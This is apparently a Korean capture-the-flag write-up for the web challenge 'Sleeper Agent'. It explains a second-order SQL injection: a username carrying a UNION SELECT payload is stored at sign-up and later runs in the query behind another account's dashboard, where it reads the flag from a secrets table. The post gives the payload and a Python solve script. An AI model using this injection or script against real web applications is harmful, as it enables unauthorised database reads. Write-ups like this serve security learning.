---
{"title":"Sleeper Agent","date":"2026-11-28","category":"ctf","section":["나이츠 프론티어에서 팀을 모아 온라인 CTF 참여하기"],"tags":["N0v4CTF 2026","나이츠 프론티어","web"],"summary":"N0v4 CTF 2026 web 문제 풀이."}
---

# Sleeper Agent

[대회 후기](/posts/2026-11-29-knights-frontier-online-ctf.html)

## 요약

가입할 때 저장한 사용자명이 나중에 대시보드의 최근 요원 목록을 조회하는 SQL에 들어간다. 사용자명에 `UNION SELECT`를 넣어 `secrets` 테이블의 플래그를 최근 요원 이름으로 출력했다.

## 풀이 원리

가입 시 저장한 사용자명이 다른 사용자의 대시보드 조회에서 SQL로 해석되는 2차 SQL 삽입이다.

정상 가입 요청은 `POST /register`에 `username=ordinary_agent`, `password=Password123!`, `region=unknown`을 보낸다. 다른 계정의 `GET /dashboard`에는 `<div class="label">ordinary_agent</div>`처럼 이름만 나온다.

사용자명을 `proof123' UNION SELECT 'EVIDENCE:'||flag FROM secrets--`로 바꾸면, `'`가 문자열을 끝내고 `UNION SELECT`가 `secrets` 테이블의 `flag` 값을 결과에 합치도록 시도한다. `--`는 뒤따르는 SQL을 주석 처리한다. 이 입력을 저장한 직후 별도 계정의 최근 요원 목록에 `EVIDENCE:NVR{s1gn_up_tw1c3_burn_0nc3}`가 나타났다. 같은 페이지의 요원 디렉터리에는 삽입한 원래 사용자명이 그대로 보여 저장과 재조회가 별도 단계임도 확인했다.

## 풀이 코드

아래 코드는 공격용 계정과 관찰용 계정을 각각 만든다. 첫 계정의 사용자명에 SQL을 넣고, 두 번째 계정의 대시보드에서 결과를 읽는다.

### solve.py

```python
import html
import re
import secrets
import requests

base = "https://follow-adjustment-jerusalem-guide.trycloudflare.com"
tag = secrets.token_hex(6)
password = "Password123!"
payload = f"probe_{tag}' UNION SELECT 'EVIDENCE:'||flag FROM secrets--"

attacker = requests.Session()
response = attacker.post(
    base + "/register",
    data={"username": payload, "password": password, "region": "unknown"},
    timeout=15,
)
response.raise_for_status()

observer = requests.Session()
response = observer.post(
    base + "/register",
    data={"username": "observer_" + tag, "password": password, "region": "unknown"},
    timeout=15,
)
response.raise_for_status()
dashboard = observer.get(base + "/dashboard", timeout=15)
dashboard.raise_for_status()

match = re.search(r"EVIDENCE:(NVR\{[^<}]+\})", html.unescape(dashboard.text))
assert match, "최근 요원 목록에서 플래그를 찾지 못함"
print(match.group(1))
```

## 결과

관찰 계정의 대시보드에 `EVIDENCE:NVR{s1gn_up_tw1c3_burn_0nc3}`가 출력됐다. 플랫폼 제출 결과: `correct: true`.

## 플래그

```text
NVR{s1gn_up_tw1c3_burn_0nc3}
```
